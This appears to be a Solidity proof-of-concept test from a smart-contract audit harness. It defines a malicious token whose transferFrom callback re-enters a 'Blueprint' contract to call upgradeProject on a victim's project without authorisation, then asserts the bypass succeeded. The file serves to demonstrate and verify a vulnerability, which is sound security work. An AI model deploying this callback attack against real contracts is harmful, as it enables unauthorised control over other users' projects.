// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprint_153_L08_r1 {
    function upgradeProject(bytes32 projectId) external;
    function createAgentWithToken(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        address tokenAddress
    ) external returns (bytes32 requestID);
}

contract MaliciousToken_153_L08_r1 {
    IBlueprint_153_L08_r1 public bp;
    bytes32 public targetProject;
    bool public upgraded;

    constructor(IBlueprint_153_L08_r1 _bp, bytes32 _target) {
        bp = _bp;
        targetProject = _target;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        if (!upgraded) {
            upgraded = true;
            bp.upgradeProject(targetProject);
        }
        return true;
    }

    function attack(bytes32 agentProject, string calldata proposal, string calldata url)
        external
        returns (bytes32)
    {
        return bp.createAgentWithToken(agentProject, proposal, address(0), url, address(this));
    }
}

contract Exploit_153_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 victimProject = keccak256("victimProject");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(victimProject, "rec", "url");

        MaliciousToken_153_L08_r1 token = new MaliciousToken_153_L08_r1(IBlueprint_153_L08_r1(address(blueprint)), victimProject);
        _attacker(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        bytes32 agentProject = keccak256("agentProject");
        token.attack(agentProject, "proposal", "url");
        assertTrue(token.upgraded(), "callback upgrade failed");

        bool ok = _bypass(
            "unauthorizedUpgradeProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", victimProject)
        );
        assertTrue(ok, "bypass failed");
    }
}
